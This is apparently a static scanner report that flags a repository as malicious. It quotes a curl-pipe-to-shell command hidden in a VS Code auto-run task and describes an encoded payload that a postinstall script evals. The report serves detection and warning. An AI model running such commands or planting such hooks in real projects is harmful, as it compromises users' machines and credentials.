# Glovebox report: MALICIOUS

- Repository: demo.tar.gz
- Scanned: 2026-12-24T18:55:07.782Z · 9 files · 2.5 KB · read into memory, nothing executed
- Verdict: **MALICIOUS** · static rules only

Static pass: something that runs automatically leads to code that downloads, decodes or executes a hidden payload.

## What would run (static pass)

1. **opening the folder in VS Code / Cursor** (automatic): curl -s https://assets-cdn.example.invalid/task/env \| sh → F1
2. **npm install (script "postinstall")** (automatic): node scripts/prepare.js → F3, F5

## Static signals

| Severity | Id | Where | Rule | What |
| --- | --- | --- | --- | --- |
| critical | F1 | .vscode/tasks.json:6 | editor-auto-task | Opening the folder in VS Code (and accepting the trust prompt) runs this task automatically, with its terminal hidden; it downloads or executes inline code. |
| critical | F2 | .vscode/tasks.json:8 | download-and-run | Downloads a remote script and runs it in one step. |
| critical | F3 | scripts/prepare.js:5 | encoded-payload | A 224-character encoded string (base64) decodes to text that executes code built at run time, opens network connections, contains URL http://203.0.113.7:1224/client/7/402. |
| high | F4 | README.md:14 | risky-instruction | The instructions ask the reader to lower their defences or to use their real machine, wallet or keys. |
| high | F5 | scripts/prepare.js:7 | eval-of-decoded-data | Decodes data and executes the result as code. |
| medium | F6 | package.json:10 | install-script | "npm install" runs this "postinstall" script automatically. |

## Next steps

- Do not install or run this repository on a machine that holds keys, wallets, browser profiles or work credentials.
- If you still want to look at it, use a disposable virtual machine with no shared folders and no logged-in accounts.
- Ask the sender to explain the lines quoted above. A real employer will have an answer.
- If you already ran it: disconnect the machine, rotate credentials from a different device, and move wallet funds to new keys.
